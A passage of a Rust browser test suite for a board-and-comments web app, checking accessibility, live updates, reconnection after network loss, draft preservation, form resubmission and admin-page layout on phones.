        "location.search.includes('days=7') && document.readyState === 'complete'",
    );
    assert!(browser.holds(
        "document.activeElement === document.body && document.querySelector('.usage [aria-sort] a').href.includes('sort=comments')"
    ));
}

/// The way in for the keyboard: over the bar, and past it to what the page is about.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_keyboard_skips_the_bar() {
    let site = Site::new();
    let (_, card) = site.card("First");
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/board"));
    browser.press(TAB);
    assert!(browser.holds(
        "document.activeElement.matches('.skip') && document.elementFromPoint(20, 20) === document.activeElement"
    ));
    browser.run("document.activeElement.click()");
    let mut before = Vec::new();
    for _ in 0..4 {
        browser.press(TAB);
        if browser.holds(&format!("document.activeElement.closest('#card-{card}')")) {
            return;
        }
        before.push(browser.see("document.activeElement.outerHTML.slice(0, 80)"));
        assert!(
            browser.holds("document.activeElement.closest('main')"),
            "{before:?}"
        );
    }
    panic!("the first card comes after {before:?}");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn an_update_waits_for_who_is_using_what_it_would_replace() {
    let site = Site::new();
    // The boxes of a task list are disabled fields, which once held every update of the page back for ever.
    let text = "Some words to select.\n\n- [x] done\n- [ ] open";
    let card = json!({"title": "Plan", "description": text});
    let card = site.agent("POST", "/cards", card);
    let key = card["key"].as_str().unwrap();
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    assert!(browser.holds("document.querySelector('.card-page input[type=checkbox]:disabled')"));
    let comments = "document.querySelectorAll('.comment').length";
    // The other live part of the page, which the same events change.
    let history = "document.querySelector('[data-live$=\"/history\"]').innerText.split('commented').length - 1";
    site.comment(key, "first");
    browser.wait(
        "the first comment",
        &format!("{comments} === 1 && {history} === 1"),
    );

    // Text being copied is not pulled away.
    browser.run(
        "getSelection().selectAllChildren(
            [...document.querySelectorAll('.card-page p')].find((p) => p.innerText.includes('select')))",
    );
    site.comment(key, "second");
    browser.wait("the history", &format!("{history} === 2"));
    assert_eq!(
        browser.see(comments),
        1,
        "the text was replaced while it was selected"
    );
    assert_eq!(
        browser.see("getSelection().toString().trim()"),
        "Some words to select."
    );
    browser.run("getSelection().removeAllRanges()");
    browser.wait("the second comment", &format!("{comments} === 2"));
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_page_catches_up_after_the_server_was_away() {
    let mut site = Site::new();
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/board"));
    let (_, before) = site.card("Before");
    browser.wait(
        "the first card",
        &format!("document.querySelector('#card-{before}')"),
    );
    browser.mark();

    site.stop();
    browser.wait(
        "the loss",
        "document.documentElement.dataset.stream === 'off'",
    );
    // Nothing else happens after it is back, so that only catching up brings this one.
    let new = json!({"title": "While you were away"});
    let new = serde_json::from_value(new).unwrap();
    let agent = Actor::agent(&site.agent_id);
    let missed = cards::create(&site.w.app, &agent, "casa", new).unwrap().id;
    site.start();
    browser.wait(
        "the missed card",
        &format!("document.querySelector('#card-{missed}')"),
    );
    assert!(browser.is_marked(), "the page was loaded again");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_page_whose_session_ended_says_so() {
    let site = Site::new();
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/board"));
    browser.run("fetch('/w/casa/board').then(() => { window.ready = true; })");
    browser.wait("an answer", "window.ready");
    site.w.execute("DELETE FROM sessions", []).unwrap();
    // The stream is refused from then on, so no event says that there is something to ask for.
    site.card("Not for you");
    browser.wait("the login page", "location.pathname === '/login'");
}

/// What stands between a browser and feedme, and can go silent: connections that are open then stay open, and
/// nothing comes through them any more. New ones work. So do a firewall that forgets, and a network that was changed.
struct Between {
    address: SocketAddr,
    /// How often it went silent. A connection from before the last time is dead.
    silences: Arc<AtomicUsize>,
}

impl Between {
    fn new(site: &Site) -> Self {
        let (listener, to) = (TcpListener::bind("127.0.0.1:0").unwrap(), site.address);
        let address = listener.local_addr().unwrap();
        let silences = Arc::new(AtomicUsize::new(0));
        let now = Arc::clone(&silences);
        std::thread::spawn(move || {
            for browser in listener.incoming() {
                let (browser, server) = (browser.unwrap(), TcpStream::connect(to).unwrap());
                let born = now.load(Ordering::SeqCst);
                for (mut from, mut to) in [
                    (browser.try_clone().unwrap(), server.try_clone().unwrap()),
                    (server, browser),
                ] {
                    let now = Arc::clone(&now);
                    std::thread::spawn(move || {
                        let mut bytes = [0; 8192];
                        while let Ok(count @ 1..) = from.read(&mut bytes) {
                            let dead = now.load(Ordering::SeqCst) != born;
                            if !dead && to.write_all(&bytes[..count]).is_err() {
                                break;
                            }
                        }
                        // Of a dead one, nobody hears that it ended either.
                        if now.load(Ordering::SeqCst) == born {
                            let _ = to.shutdown(Shutdown::Write);
                        } else {
                            std::mem::forget(to);
                        }
                    });
                }
            }
        });
        Self { address, silences }
    }

    fn go_silent(&self) {
        self.silences.fetch_add(1, Ordering::SeqCst);
    }
}

/// The stream's connection dies without a word. The page notices, says so, and shows what it missed.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_page_notices_that_its_connection_went_silent() {
    let site = Site::new();
    let (key, _) = site.card("The old title");
    let between = Between::new(&site);
    let browser = Browser::of(&site);
    // The page's own steps of 10 s are taken by hand, and what it hears is counted.
    let source = "const every = window.setInterval;
        window.setInterval = (what, time, ...more) => {
            if (time === 10000) window.step = what;
            else return every(what, time, ...more);
        };
        window.heard = 0;
        const listen = EventSource.prototype.addEventListener;
        EventSource.prototype.addEventListener = function (type, what) {
            listen.call(this, type, (event) => { if (type === 'ping') window.heard += 1; what(event); });
        };";
    browser.chrome(
        "Page.addScriptToEvaluateOnNewDocument",
        json!({ "source": source }),
    );
    browser.follow(&format!("http://{}/w/casa/cards/{key}", between.address));
    browser.mark();
    browser.run(
        "window.said = document.getElementById('said');
        window.states = [];
        new MutationObserver(() => states.push(document.documentElement.dataset.stream))
            .observe(document.documentElement, { attributeFilter: ['data-stream'] });",
    );
    // Quiet is not silent, for as long as the server says that it is there: it does so every 15 s.
    for _ in 0..2 {
        browser.run("window.before = heard; for (let n = 0; n < 4; n += 1) step()");
        browser.wait_for(Duration::from_secs(40), "a ping", "heard > before");
    }
    assert_eq!(browser.see("states"), json!([]));
    assert_eq!(browser.see("said.textContent"), "");

    between.go_silent();
    let path = format!("/cards/{key}");
    site.agent("PATCH", &path, json!({ "title": "The new title" }));
    assert!(browser.holds("document.querySelector('main').innerText.includes('The old title')"));
    browser.run("for (let n = 0; n < 5; n += 1) step(); window.first = said.textContent");
    assert_eq!(browser.see("states[0]"), "off");
    assert!(browser.holds("first && first === document.querySelector('.live .off').textContent"));
    // What the browser kept open for its next requests died as well, and each of them is given up in its turn.
    let start = Instant::now();
    while !browser.holds(
        "document.documentElement.dataset.stream === 'on'
            && document.querySelector('main').innerText.includes('The new title')",
    ) {
        assert!(start.elapsed() < Duration::from_secs(90), "no way back");
        browser.run("step()");
        std::thread::sleep(Duration::from_secs(1));
    }
    assert!(browser.holds(
        "said.isConnected && said.textContent === document.querySelector('.live .on').textContent"
    ));
    assert!(browser.is_marked(), "the page was loaded again");
}

/// What a screen reader announces is one element, there from the start, which no update makes again.
#[test]
#[ignore = "needs ChromeDriver"]
fn an_update_announces_nothing_again() {
    let site = Site::new();
    let (key, _) = site.card("Code");
    site.comment(&key, "```sh\nls\n```");
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.run(
        "window.said = document.querySelector('#said[role=status]');
        Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: async () => {} } });",
    );
    browser.click(".markdown .copy button");
    browser.wait(
        "the word",
        "said.textContent && said.textContent === document.querySelector('.markdown .copy button').dataset.done",
    );
    browser.wait("the end of it", "!said.textContent");
    site.comment(&key, "```sh\npwd\n```");
    browser.wait(
        "the update",
        "document.querySelectorAll('.markdown .copy button').length === 2",
    );
    assert!(browser.holds("said.isConnected && !said.textContent"));
    assert_eq!(
        browser.see("document.querySelectorAll('[data-live] :is([role=status], [role=alert], [aria-live])').length"),
        0
    );
}

/// Drafts go away on logging out, for who comes to the computer next. What is on the screen of another tab stays.
#[test]
#[ignore = "needs ChromeDriver"]
fn logging_out_in_another_tab_leaves_what_is_being_written() {
    let site = Site::new();
    let (key, _) = site.card("Discuss");
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.type_in(".comment-form textarea", "Half a thought");
    browser.mark();
    // Told apart from the page that would be loaded instead.
    browser.run(
        "const ask = window.fetch;
        window.fetch = async (...what) => {
            const answer = await ask(...what);
            if (answer.redirected) window.refused = true;
            return answer;
        };",
    );
    let writing = browser.request("GET", format!("{}/window", browser.session), &json!({}));
    let other = browser.post("window/new", &json!({ "type": "tab" }));
    browser.post("window", &json!({ "handle": other["handle"] }));
    browser.open(&site.url("/w/casa/board"));
    browser.run("document.querySelector('form[action=\"/logout\"]').requestSubmit()");
    browser.wait("the login page", "location.pathname === '/login'");
    assert_eq!(
        browser.see("Object.keys(localStorage).filter((key) => key.startsWith('draft:')).length"),
        0
    );

    browser.post("window", &json!({ "handle": writing }));
    site.comment(&key, "Not for who is logged out");
    browser.wait("the refusal", "window.refused");
    // Loading the page again would have begun by now.
    browser.run("setTimeout(() => { window.later = true; }, 500)");
    browser.wait("a moment", "window.later");
    assert!(browser.is_marked());
    let value = "document.querySelector('.comment-form textarea').value";
    assert_eq!(browser.see(value), "Half a thought");
    // Posting it asks who it is from, and takes the text along.
    browser.click(".comment-form button.primary");
    browser.wait(
        "the login page",
        "document.querySelector('input[type=password]')",
    );
    assert!(browser.holds("[...document.querySelectorAll('form input, form textarea')].some((one) => one.value === 'Half a thought')"));
}

/// Of an image and of a diagram. Leaving it is not leaving the viewer, and leaving that is to be where one was.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_viewer_fills_the_screen_and_comes_back() {
    let site = Site::new();
    let (key, _) = site.card("Larger");
    site.comment(&key, "```mermaid\nflowchart LR\n  A --> B\n```");
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.run(
        "const link = document.createElement('a');
        Object.assign(link, { href: '/assets/favicon.svg', textContent: 'an image', id: 'image' });
        link.dataset.image = 'made.png';
        document.querySelector('main').prepend(link);",
    );
    browser.wait(
        "the drawing",
        "document.querySelector('.drawing iframe')?.offsetHeight > 20",
    );
    for (opener, shown) in [("#image", "img"), (".diagram .larger", "iframe")] {
        browser.click(opener);
        browser.wait(
            "the viewer",
            &format!("document.querySelector('.viewer[open] .stage {shown}')?.offsetWidth"),
        );
        let full = ".viewer[open] [data-do=full]";
        browser.click(full);
        browser.wait(
            "the full screen",
            "document.fullscreenElement?.closest('.viewer')",
        );
        assert!(browser.holds(&format!(
            "document.fullscreenElement.contains(document.querySelector('.viewer .stage {shown}'))
                && document.fullscreenElement.contains(document.activeElement)
                && document.querySelector('.viewer .stage').clientHeight > innerHeight / 2"
        )));
        // By the button, and by the keyboard, which goes back one step at a time.
        browser.click(full);
        browser.wait("the way back", "!document.fullscreenElement");
        browser.click(full);
        browser.wait("the full screen again", "document.fullscreenElement");
        browser.press(ESCAPE);
        browser.wait("the way back by Escape", "!document.fullscreenElement");
        assert!(
            browser
                .holds("document.querySelector('.viewer[open]')?.contains(document.activeElement)")
        );
        browser.press(ESCAPE);
        browser.wait("the end", "!document.querySelector('.viewer[open]')");
        browser.wait(
            "the focus",
            &format!("document.activeElement.matches('{opener}')"),
        );
    }
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_server_may_have_live_in_its_name() {
    let site = Site::new();
    let (key, _) = site.card("Pictures");
    let at = format!("http://live.localhost:{}", site.address.port());
    let browser = Browser::signed_in_at(&site, "ana", &format!("{at}/healthz"));
    browser.follow(&format!("{at}/w/casa/cards/{key}"));
    browser.wait(
        "what takes images",
        "performance.getEntriesByType('resource').some(({ name }) => name.includes('/assets/images.js'))",
    );
}

// ---- Writing ----

#[test]
#[ignore = "needs ChromeDriver"]
fn what_is_being_written_is_never_lost() {
    let site = Site::new();
    let (key, _) = site.card("Discuss");
    let browser = Browser::of(&site);
    // Enough of them for the page to scroll.
    for n in 0..8 {
        site.comment(
            &key,
            &format!("Long before, {n}.\n\nWith\n\nsome\n\nheight."),
        );
    }
    let url = site.url(&format!("/w/casa/cards/{key}"));
    let field = ".comment-form textarea";
    let value = "document.querySelector('.comment-form textarea').value";
    let drafts = "Object.keys(localStorage).filter((key) => key.startsWith('draft:')).length";
    browser.follow(&url);
    browser.type_in(field, "Half a thou");

    // Agents go on commenting above it, and the box stays under the eyes, with the caret in it.
    let top =
        "Math.round(document.querySelector('.comment-form textarea').getBoundingClientRect().top)";
    browser.run("document.querySelector('.comment-form textarea').scrollIntoView({block: 'center', behavior: 'instant'})");
    let at = browser.see(top);
    for n in 0..5 {
        site.comment(
            &key,
            &format!("From an agent, {n}.\n\nWith\n\nsome\n\nheight."),
        );
    }
    browser.wait(
        "the comments",
        "document.querySelectorAll('.comment').length === 13",
    );
    let moved = (browser.see(top).as_i64().unwrap() - at.as_i64().unwrap()).abs();
    assert!(moved <= 2, "the box moved by {moved} pixels");
    browser.press("g");
    assert_eq!(browser.see(value), "Half a thoug");

    // Gone and back: it is there, and says why.
    browser.open(&site.url("/w/casa/board"));
    browser.follow(&url);
    assert_eq!(browser.see(value), "Half a thoug");
    assert!(browser.holds("!document.querySelector('.comment-form .notice').hidden"));

    // Posted: it is a comment, and the box is empty from now on.
    browser.type_in(field, "ht, finished");
    browser.click(".comment-form button.primary");
    browser.wait("the comment", POSTED);
    browser.wait(
        "the text",
        "document.querySelector(location.hash).innerText.includes('Half a thought, finished')",
    );
    assert_eq!(browser.see(drafts), 0);
    browser.follow(&url);
    assert_eq!(browser.see(value), "");

    // Whoever comes to this browser next does not find it.
    browser.type_in(field, "a secret");
    assert_eq!(browser.see(drafts), 1);
    browser.open(&site.url("/w/casa/board"));
    browser.run("document.querySelector('form[action=\"/logout\"]').requestSubmit()");
    browser.wait("the login page", "location.pathname === '/login'");
    assert_eq!(browser.see(drafts), 0);
}

/// The text in the box for a comment, and whether it says that it was not sent.
#[track_caller]
fn assert_box(browser: &Browser, text: &str, unsent: bool) {
    let form = "document.querySelector('.comment-form')";
    assert_eq!(browser.see(&format!("{form}.elements.body.value")), text);
    let hidden = browser.see(&format!("{form}.querySelector('.notice').hidden"));
    assert_eq!(hidden, !unsent, "the notice");
}

/// The card's page, all of it, after a comment was taken.
const POSTED: &str = "document.readyState === 'complete' && location.hash.startsWith('#comment-')";

/// Back to a form's answer that never came, and loads it again, which sends the form. Chrome may send it by
/// itself on the way back, now that the server answers: then the comment is there already.
fn send_again(browser: &Browser) {
    browser.back();
    let failed = "location.protocol === 'chrome-error:'";
    let settled = format!("{failed} || {POSTED}");
    browser.wait("the failure, or the comment", &settled);
    if browser.see(failed) == true {
        browser.post("refresh", &json!({}));
    }
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_comment_sent_again_is_not_offered_once_more() {
    let mut site = Site::new();
    let (key, _) = site.card("Discuss");
    let (other, _) = site.card("Another");
    let browser = Browser::of(&site);
    let url = site.url(&format!("/w/casa/cards/{key}"));
    let field = ".comment-form textarea";
    browser.open(&url);
    browser.type_in(field, "Only once");
    site.stop();
    browser.click(".comment-form button.primary");
    browser.wait("the failure", "!document.querySelector('.comment-form')");
    site.start();

    // Another page meanwhile, then back, and sent again.
    browser.open(&site.url(&format!("/w/casa/cards/{other}")));
    assert_box(&browser, "", false);
    send_again(&browser);
    browser.wait("the comment", POSTED);
    assert_eq!(
        browser.see("document.querySelectorAll('.comment').length"),
        1
    );
    assert_box(&browser, "", false);
    browser.open(&url);
    assert_box(&browser, "", false);

    // So with the correction of one.
    browser.click(".comment a[href$='/edit']");
    browser.wait("the form", "location.pathname.endsWith('/edit')");
    let edit = browser.see("location.href");
    browser.type_in(field, &format!("{END} more"));
    site.stop();
    browser.click(".comment-form button.primary");
    browser.wait("the failure", "!document.querySelector('.comment-form')");
    site.start();
    browser.open(&site.url("/w/casa/board"));
    send_again(&browser);
    browser.wait("the comment", POSTED);
    browser.open(edit.as_str().unwrap());
    assert_box(&browser, "Only once more", false);
    assert_eq!(browser.see("document.cookie"), "");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_comment_that_was_not_posted_is_kept() {
    let mut site = Site::new();
    let (key, _) = site.card("Discuss");
    site.comment(&key, "From before");
    let browser = Browser::of(&site);
    let url = site.url(&format!("/w/casa/cards/{key}"));
    let field = ".comment-form textarea";
    browser.open(&url);
    let comment = browser.see("document.querySelector('.comment').id");
    let comment = format!("{url}#{}", comment.as_str().unwrap());
    browser.type_in(field, "Not sent");
    site.stop();
    browser.click(".comment-form button.primary");
    browser.wait("the failure", "!document.querySelector('.comment-form')");
    site.start();

    // A link to a comment is not the answer to having posted one.
    browser.open(&site.url("/w/casa/board"));
    browser.open(&comment);
    assert_box(&browser, "Not sent", true);

    // What is written while another tab posts what was there before stays.
    browser.run("window.other = open(location.pathname)");
    let tabs = browser.request(
        "GET",
        format!("{}/window/handles", browser.session),
        &json!({}),
    );
    let tab = |n: usize| browser.post("window", &json!({ "handle": tabs[n] }));
    tab(1);
    browser.wait(
        "the form",
        "document.querySelector('.comment-form textarea')?.value",
    );
    browser.type_in(field, ", and more");
    tab(0);
    browser.click(".comment-form button.primary");
    browser.wait(
        "the comment",
        "document.querySelectorAll('.comment').length === 2",
    );
    tab(1);
    browser.type_in(field, " of it");
    browser.open(&site.url("/w/casa/board"));
    browser.open(&url);
    assert_box(&browser, "Not sent, and more of it", true);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_form_on_its_way_is_not_sent_again() {
    let site = Site::new();
    let (key, _) = site.card("Discuss");
    let browser = Browser::signed_in(&site, "root");
    let boards = || {
        let casa = site.w.raw_of("casa");
        let count = casa.query_row("SELECT count(*) FROM boards", [], |row| row.get(0));
        count.map(|n: i64| n).unwrap()
    };
    let casa = site.w.raw_of("casa");
    let board = casa.query_row("SELECT id FROM boards", [], |row| row.get::<_, String>(0));
    let board = board.unwrap();
    let before = boards();

    // What the button says goes along: without it there is nothing to do.
    let settings = site.url(&format!("/w/casa/boards/{board}"));
    let (button, name) = (
        "button[value=create_board]",
        "form:has(button[value=create_board]) [name=name]",
    );
    browser.open(&settings);
    browser.type_in(name, "Site");
    browser.slow(500);
    browser.click_twice(button);
    browser.wait(
        "the new board",
        &format!("!location.pathname.endsWith('{board}')"),
    );
    assert!(!browser.holds("document.querySelector('[role=alert]')"));
    assert_eq!(boards(), before + 1);

    // Back on the page, it can be sent once more.
    browser.slow(0);
    browser.back();
    browser.wait(
        "the form",
        &format!("location.pathname.endsWith('{board}') && document.readyState === 'complete'"),
    );
    browser.type_in(name, " two");
    browser.click(button);
    browser.wait(
        "the other board",
        &format!("!location.pathname.endsWith('{board}')"),
    );
    assert_eq!(boards(), before + 2);

    // A comment, too, and what is written after it was sent stays.
    browser.open(&site.url(&format!("/w/casa/cards/{key}")));
    browser.type_in(".comment-form textarea", "Only once");
    browser.slow(500);
    browser.click_twice(".comment-form button.primary");
    browser.wait("the comment", POSTED);
    let shown = "document.querySelectorAll('.comment').length";
    assert_eq!(browser.see(shown), 1);
    assert_box(&browser, "", false);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_administration_fits_a_phone() {
    let site = Site::new();
    let title = format!("Revert {} on main", "9f2c4e7a1b8d3f60".repeat(4));
    let (key, _) = site.card(&title);
    let report = json!({ "type": "card", "id": key, "reason": "9f2c4e7a1b8d3f60".repeat(4) });
    let reference = site.agent("POST", "/reports", report)["reference"].clone();
    let browser = Browser::signed_in(&site, "root");
    let fits = "document.documentElement.scrollWidth <= innerWidth";
    let (report, usage) = (
        format!("/admin/reports/{}", reference.as_str().unwrap()),
        "/admin/usage",
    );
    browser.width(320);
    for path in [
        "/admin",
        "/admin/reports",
        &report,
        "/admin/files",
        "/admin/overview",
        usage,
        "/admin/database",
        "/admin/log",
    ] {
        browser.open(&site.url(path));
        assert!(browser.holds(fits), "{path} is wider than the screen");
        // Its box is in 80-manage.css: a ground of its own, with no edge.
        let boxed = "[...document.querySelectorAll('.notice')].every((notice) => getComputedStyle(notice).backgroundColor !== 'rgba(0, 0, 0, 0)')";
        assert!(browser.holds(boxed), "a notice of {path}");
        if path == report {
            continue;
        }
        // Where the person is shows, without a scroll.
        let tab = "document.querySelector('nav.tabs [aria-current=page]').getBoundingClientRect()";
        assert!(
            browser.holds(&format!("{tab}.left >= 0 && {tab}.right <= innerWidth")),
            "the tab of {path} is off the screen"
        );
    }

    // Japanese and Chinese may break between any two characters: a head of one to a line is not read.
    browser.chrome("Network.enable", json!({}));
    for language in ["ja", "zh-Hans", "zh-Hant", "ko"] {
        let headers = json!({"headers": {"Accept-Language": language}});
        browser.chrome("Network.setExtraHTTPHeaders", headers);
        for width in [320, 390] {
            browser.width(width);
            browser.open(&site.url(usage));
            assert_eq!(browser.see("document.documentElement.lang"), language);
            let tallest = "Math.max(...[...document.querySelectorAll('.usage thead th')].map((head) => head.offsetHeight))";
            let tallest = browser.see(tallest).as_f64().unwrap();
            assert!(tallest < 60.0, "{language} at {width}: {tallest}");
            assert!(browser.holds(fits), "{language} at {width}");
        }
    }
}

/// On a phone the tables of the administration are wider than the screen: that shows, what they are about fits beside
/// the names of the rows, and each row keeps its line under the column that stays.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_wide_table_of_the_administration_is_read_on_a_phone() {
    let site = Site::new();
    let browser = Browser::signed_in(&site, "root");
    browser.width(390);
    let table = "document.querySelector('.usage')";
    for path in ["/admin/usage", "/admin/overview", "/admin/database"] {
        browser.open(&site.url(path));
        // The first of the overview is the one day by day.
        browser.run("document.querySelectorAll('details').forEach((more) => more.open = true)");
        assert!(
            browser.holds(&format!("{table}.scrollWidth > {table}.clientWidth")),
            "{path} has nothing to scroll: this tests nothing"
        );
        // The background of what scrolls is the shade, and what covers it at the end.
        let shade = format!("getComputedStyle({table}).backgroundAttachment");
        assert_eq!(browser.see(&shade), "local, scroll", "{path}");
    }
    // Of the files' table, still open: the whole of the first one's column, and the start of the second's.
    let left = format!("{table}.getBoundingClientRect().left + {table}.clientWidth");
    let files = "document.querySelectorAll('.usage')[0].querySelectorAll('thead th.number')";
    assert!(
        browser.holds(&format!(
            "{files}[1].getBoundingClientRect().right <= {left}"
        )),
        "two files do not fit beside the names of the rows"
    );
}

/// The column that stays is rounded to pixels by itself: a line that each cell drew was lost under the next one's
/// background, or a pixel off. So this looks at the pixels, at the ratios phones have, where rows end between two.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_row_of_a_table_that_scrolls_has_one_line() {
    let site = Site::new();
    let browser = Browser::signed_in(&site, "root");
    browser.chrome("Network.enable", json!({}));
    // On a phone it lies over the last row, for as long as something scrolls.
    browser.chrome("Emulation.setScrollbarsHidden", json!({"hidden": true}));
    let mut rows = 0;
    let all = ["/admin/overview", "/admin/usage", "/admin/database"];
    for (language, paths) in [("es", &all[..]), ("ar", &all[..1])] {
        let headers = json!({"headers": {"Accept-Language": language}});
        browser.chrome("Network.setExtraHTTPHeaders", headers);
        for path in paths {
            browser.open(&site.url(path));
            browser.run("document.querySelectorAll('details').forEach((more) => more.open = true)");
            for ratio in [1.0, 2.625, 3.0] {
                let phone = json!({"width": 390, "height": 844, "deviceScaleFactor": ratio, "mobile": true});
                browser.chrome("Emulation.setDeviceMetricsOverride", phone);
                let tables = browser.see("document.querySelectorAll('.usage').length");
                for table in 0..tables.as_u64().unwrap() {
                    browser.run(&format!(
                        "document.querySelectorAll('.usage')[{table}].scrollIntoView({{ behavior: 'instant' }})"
                    ));
                    let shot = browser.chrome("Page.captureScreenshot", json!({}));
                    let seen = browser.see(
                        &LINES
                            .replace("TABLE", &table.to_string())
                            .replace("SHOT", shot["data"].as_str().unwrap()),
                    );
                    let at = format!("table {table} of {path} in {language} at {ratio}");
                    assert_eq!(seen["wrong"], json!([]), "{at}");
                    rows += seen["rows"].as_u64().unwrap();
                }
            }
        }
    }
    assert!(rows > 100, "{rows} rows: this tests next to nothing");
}

/// Of the rows of a table that are on the screen, but for the last, those without the same line under their first two cells: a row of
/// pixels that differs from the ground from end to end, and as much in the one as in the other.
const LINES: &str = "(async () => {
    const bytes = Uint8Array.from(atob('SHOT'), (c) => c.charCodeAt());
    const image = await createImageBitmap(new Blob([bytes], { type: 'image/png' }));
    const canvas = new OffscreenCanvas(image.width, image.height).getContext('2d', { willReadFrequently: true });
    canvas.drawImage(image, 0, 0);
    const box = document.querySelectorAll('.usage')[TABLE], ratio = devicePixelRatio, wrong = [];
    // Without the end, where a shade says that there is more.
    const sides = box.getBoundingClientRect(), rtl = document.documentElement.dir === 'rtl';
    const from = sides.left + (rtl ? 20 : 0), to = sides.right - (rtl ? 0 : 20);
    let rows = 0;
    // The last one ends with the sheet, and has none.
    for (const row of [...box.querySelectorAll('tr')].slice(0, -1)) {
        const [first, second] = [...row.children].map((cell) => cell.getBoundingClientRect());
        const top = Math.floor((first.bottom - 3) * ratio), high = Math.ceil(5 * ratio);
        if (!second || top < 0 || top + high > image.height) continue;
        // How far each row of pixels is from the ground: at the least, and on average.
        const measure = (cell) => {
            const left = Math.ceil(Math.max(cell.left, from) * ratio) + 1;
            const wide = Math.floor(Math.min(cell.right, to) * ratio) - 1 - left;
            const { data } = canvas.getImageData(left, top, wide, high);
            return Array.from({ length: high }, (_, y) => {
                const apart = Array.from({ length: wide }, (_, x) => [0, 1, 2].reduce((sum, colour) =>
                    sum + Math.abs(data[(y * wide + x) * 4 + colour] - data[x * 4 + colour]), 0));
                return [Math.min(...apart), apart.reduce((sum, value) => sum + value) / wide];
            });
        };
        const [a, b] = [measure(first), measure(second)];
        rows++;
        const drawn = (lines) => lines.some(([least]) => least > 20);
        if (!drawn(a) || !drawn(b) || a.some(([, mean], y) => Math.abs(mean - b[y][1]) > 6)) wrong.push([row.innerText, a, b]);
    }
    return { rows, wrong };
})()";

#[test]
#[ignore = "needs ChromeDriver"]
fn spaces_are_no_draft() {
    let site = Site::new();
    let (key, _) = site.card("Discuss");
    let browser = Browser::of(&site);
    let url = site.url(&format!("/w/casa/cards/{key}"));
    browser.open(&url);
    browser.type_in(".comment-form textarea", "  \n ");
    browser.open(&site.url("/w/casa/board"));
    browser.open(&url);
    assert_box(&browser, "", false);
    // Nor one that was kept by a version from before.
    browser.run("document.querySelector('.comment-form textarea').value = 'a'; document.querySelector('.comment-form textarea').dispatchEvent(new Event('input'))");
    browser.run("for (const key of Object.keys(localStorage)) localStorage[key] = '\\n   '");
    browser.open(&url);
    assert_box(&browser, "", false);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn images_are_pasted_dropped_and_looked_at() {
    let site = Site::new();
    let (key, _) = site.card("Pictures");
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.wait(
        "what takes images",
        "performance.getEntriesByType('resource').some(({ name }) => name.includes('/assets/images.js'))",
    );
    browser.run(&format!(
        "window.png = (name, more = 0) => new File([Uint8Array.from(atob('{PNG}'), (c) => c.charCodeAt()),
            new Uint8Array(more)], name, {{ type: 'image/png' }});
         window.give = (type, on, files, text) => {{
            const data = new DataTransfer();
            for (const file of files) data.items.add(file);
            if (text) data.setData('text/plain', text);
            const event = type === 'paste'
                ? new ClipboardEvent(type, {{ clipboardData: data, bubbles: true, cancelable: true }})
                : new DragEvent(type, {{ dataTransfer: data, bubbles: true, cancelable: true }});
            on.dispatchEvent(event);
            return event.defaultPrevented;
         }};
         window.box = document.querySelector('.comment-form textarea');
         window.field = document.querySelector('.comment-form [type=file]');"
    ));
    let names = "[...field.files].map((file) => file.name).join()";
    // Without an image, a comment needs text.
    assert!(browser.holds("box.required && !box.form.checkValidity()"));
    assert!(browser.holds("give('paste', box, [png('one.png')])"));
    assert!(browser.holds("give('drop', box, [png('two.png')])"));
    assert_eq!(browser.see(names), "one.png,two.png");
    assert!(browser.holds("box.form.checkValidity()"));
    // A picture that only comes along with text is left out, and one dropped elsewhere does not replace the page.
    assert!(!browser.holds("give('paste', box, [png('of-the-text.png')], 'the text')"));
    assert!(browser.holds("give('drop', document.querySelector('h2'), [png('missed.png')])"));
    assert_eq!(browser.see(names), "one.png,two.png");
    // Too much is said before it is sent.
    browser.run("give('paste', box, [png('huge.png', Number(field.dataset.max))])");
    assert_eq!(
        browser.see("field.validationMessage"),
        browser.see("field.dataset.tooLarge")
    );
    browser.run("field.value = ''; field.dispatchEvent(new Event('change', { bubbles: true })); give('paste', box, [png('one.png')])");
    assert_eq!(browser.see("field.validationMessage"), "");

    browser.click(".comment-form button.primary");
    browser.wait("the comment", POSTED);
    browser.wait(
        "the stream",
        "document.documentElement.dataset.stream === 'on'",
    );
    let image = ".comment a[data-image]";
    browser.click(image);
    browser.wait(
        "the image",
        "document.querySelector('.viewer[open] img')?.naturalWidth === 1",
    );
    // Nothing of the window was on the page before.
    assert!(browser.holds("document.activeElement.matches('.viewer .stage')"));
    let level = "document.querySelector('.viewer output').textContent";
    assert_eq!(browser.see(level), "100%");
    browser.press("+");
    assert_eq!(browser.see(level), "125%");
    browser.press("-");
    browser.press("-");
    assert_eq!(browser.see(level), "80%");
    browser.press("0");
    assert_eq!(browser.see(level), "100%");
    // One pixel, 8 times as large, is still in the middle, and larger than the window it can be moved.
    let places = "(() => { const [a, b] = ['.stage', '.stage img'].map((css) =>
        document.querySelector(`.viewer ${css}`).getBoundingClientRect());
        return Math.abs(a.left + a.width / 2 - b.left - b.width / 2) < 1; })()";
    for _ in 0..12 {
        browser.press("+");
    }
    assert_eq!(browser.see(level), "800%");
    assert!(browser.holds(places));
    browser.click(".viewer [data-do=fit]");
    assert_eq!(browser.see(level), "100%");
